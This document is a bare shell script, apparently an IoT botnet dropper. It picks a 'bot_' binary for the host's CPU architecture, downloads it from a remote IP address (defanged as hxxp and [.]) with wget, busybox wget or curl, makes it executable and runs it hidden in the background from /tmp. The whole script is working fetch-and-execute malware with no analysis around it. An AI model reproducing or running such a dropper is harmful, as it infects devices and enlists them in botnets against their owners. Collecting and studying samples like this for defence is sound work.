#!/bin/sh
M=`uname -m`
case "$M" in
  aarch64|arm64) N=bot_aarch64 ;;
  armv7*|armv6*) N=bot_armv7l ;;
  arm*) N=bot_armv5l ;;
  mipsel*|mips64el*) N=bot_mipsel ;;
  mips*) N=bot_mips ;;
  i386|i486|i586|i686) N=bot_x86 ;;
  *) N=bot_x86_64 ;;
esac
cd /tmp 2>/dev/null || cd /var/tmp 2>/dev/null || cd /
if wget -O "$N" "hxxp://2.26.252[.]209:8000/$N" >/dev/null 2>&1; then
  :
elif busybox wget -O "$N" "hxxp://2.26.252[.]209:8000/$N" >/dev/null 2>&1; then
  :
else
  curl -fsSL -o "$N" "hxxp://2.26.252[.]209:8000/$N" || exit 1
fi
chmod 755 "$N"
./"$N" >/dev/null 2>&1 &
